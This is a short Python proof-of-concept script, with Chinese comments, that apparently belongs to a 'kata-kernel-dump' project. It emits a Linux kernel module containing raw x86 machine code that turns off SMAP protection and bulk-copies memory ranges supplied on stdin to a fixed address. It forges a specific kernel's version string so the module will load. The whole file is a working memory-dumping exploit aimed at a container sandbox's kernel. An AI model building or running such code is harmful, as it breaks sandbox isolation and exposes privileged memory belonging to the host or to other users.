#!/usr/bin/env python3
"""生成"按 N 段映射区间连续拷贝"的 .ko：参数 stdin 每行 src len dst"""
import struct, sys
sys.path.insert(0, "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc")
from mkko2 import build

def code(ranges, dst0):
    c = b"\x0f\x01\xcb"                      # stac
    dst = dst0
    for src, ln in ranges:
        c += b"\x48\xbe" + struct.pack("<Q", src)
        c += b"\x48\xbf" + struct.pack("<Q", dst)
        c += b"\x48\xb9" + struct.pack("<Q", ln)
        c += b"\xf3\xa4"                     # rep movsb
        dst += (ln + 0xFFF) & ~0xFFF
    c += b"\x0f\x01\xca"                     # clac
    c += b"\x31\xc0\xc3"
    return c, dst - dst0

if __name__ == "__main__":
    rs, dst0 = [], 0x30000000
    for line in sys.stdin:
        p = line.split()
        if len(p) >= 2:
            rs.append((int(p[0], 16), int(p[1], 0)))
    if not rs:
        sys.exit("no ranges")
    c, total = code(rs, dst0)
    out = sys.argv[1] if len(sys.argv) > 1 else "logs/d.ko"
    build(rs[0][0], b"", out, "6.6.95.bck.4-rc6-amd64 SMP mod_unload modversions ",
          name=("dm%05d" % (len(rs) % 100000 + 100000))[:16].encode(), code=c)
    print("ranges=%d total_out=%#x 首段=%#x+%#x" % (len(rs), total, rs[0][0], rs[0][1]))
